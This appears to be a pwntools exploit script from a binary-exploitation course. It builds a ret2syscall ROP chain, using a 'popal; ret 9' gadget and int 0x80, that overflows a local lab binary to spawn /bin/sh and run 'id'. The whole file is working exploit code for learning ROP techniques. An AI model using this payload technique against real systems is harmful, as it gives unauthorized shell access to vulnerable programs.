#!/usr/bin/env python3
"""ret2syscall：静态程序里凑出 execve("/bin/sh", NULL, NULL)。

课件链：pop eax;ret / pop ecx ebx;ret / pop edx;ret / int 0x80。
本机 glibc 2.35 静态链接出的二进制里找不到 pop ecx;ret 与 pop edx;ret，
只找到一条 popal; ret 9（0x8051da1）——它一次弹出 EDI/ESI/EBP/EBX/EDX/ECX/EAX，
正好把四个参数寄存器一起设置好，后面接 int 0x80 等价于课件的写法。
"""
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2syscall"
OFFSET = 108

elf = ELF(BIN)
popal = 0x08051DA1          # popal ; ret 9
assert elf.read(popal, 4) == b"\x61\xc2\x09\x00", "popal gadget 地址已变化"
int80 = next(elf.search(asm("int 0x80"), executable=True))
sh = elf.symbols["sh"]

log.success("popal;ret 9 = %#x" % popal)
log.success("int 0x80 = %#x, \"/bin/sh\" = %#x" % (int80, sh))

payload = flat(
    b"A" * OFFSET,
    popal,
    0, 0, 0, 0,     # EDI, ESI, EBP, ESP（ESP 被 popal 忽略）
    sh,             # EBX = "/bin/sh"
    0,              # EDX = 0
    0,              # ECX = 0
    11,             # EAX = 0xb
    int80,          # ret 9 返回到 int 0x80
    b"C" * 9,       # 被 ret 9 跳过
)
log.info("payload = %d bytes" % len(payload))

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2SYSCALL_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
